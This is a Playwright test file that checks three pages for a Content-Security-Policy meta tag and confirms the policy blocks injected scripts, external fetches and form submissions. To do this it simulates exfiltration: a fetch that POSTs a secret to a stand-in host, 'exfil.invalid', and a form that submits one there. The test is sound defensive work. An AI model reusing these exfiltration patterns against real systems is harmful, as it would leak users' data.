import { expect, test } from '@playwright/test';

const BLOCKED_ORIGIN = 'https://exfil.invalid';

for (const path of ['/read.html', '/embed.html', '/s/']) {
  test(`${path} ships a CSP that blocks injected forms, external fetches, and inline scripts (#677)`, async ({ page }) => {
    const externalRequests: string[] = [];
    await page.route(`${BLOCKED_ORIGIN}/**`, async route => {
      externalRequests.push(route.request().url());
      await route.abort();
    });

    await page.goto(path);
    const meta = page.locator('meta[http-equiv="Content-Security-Policy"]');
    await expect(meta).toHaveCount(1);
    const policy = await meta.getAttribute('content');
    expect(policy).toContain("form-action 'none'");
    expect(policy).toContain("base-uri 'none'");
    expect(policy).toContain("object-src 'none'");
    expect(policy).toContain("frame-src 'none'");

    const result = await page.evaluate(async origin => {
      const violations: string[] = [];
      document.addEventListener('securitypolicyviolation', event => {
        violations.push(event.effectiveDirective || event.violatedDirective);
      });

      let fetchBlocked = false;
      try {
        await fetch(`${origin}/leak`, { method: 'POST', body: 'secret' });
      } catch {
        fetchBlocked = true;
      }

      const script = document.createElement('script');
      script.textContent = 'window.__cspInlineRan = true;';
      document.body.appendChild(script);
      const inlineRan = Boolean((window as unknown as { __cspInlineRan?: boolean }).__cspInlineRan);

      const form = document.createElement('form');
      form.action = `${origin}/steal`;
      form.method = 'POST';
      const input = document.createElement('input');
      input.name = 'secret';
      input.value = 'value';
      form.appendChild(input);
      document.body.appendChild(form);
      form.requestSubmit();

      await new Promise(resolve => setTimeout(resolve, 150));
      return { violations, fetchBlocked, inlineRan, stillOnPage: location.href };
    }, BLOCKED_ORIGIN);

    expect(result.fetchBlocked).toBe(true);
    expect(result.inlineRan).toBe(false);
    expect(result.stillOnPage).toContain(path);
    expect(result.violations.some(d => d.startsWith('connect-src') || d === 'default-src')).toBe(true);
    expect(result.violations.some(d => d.startsWith('script-src') || d === 'default-src')).toBe(true);
    expect(result.violations.some(d => d === 'form-action')).toBe(true);
    expect(externalRequests).toEqual([]);
  });
}
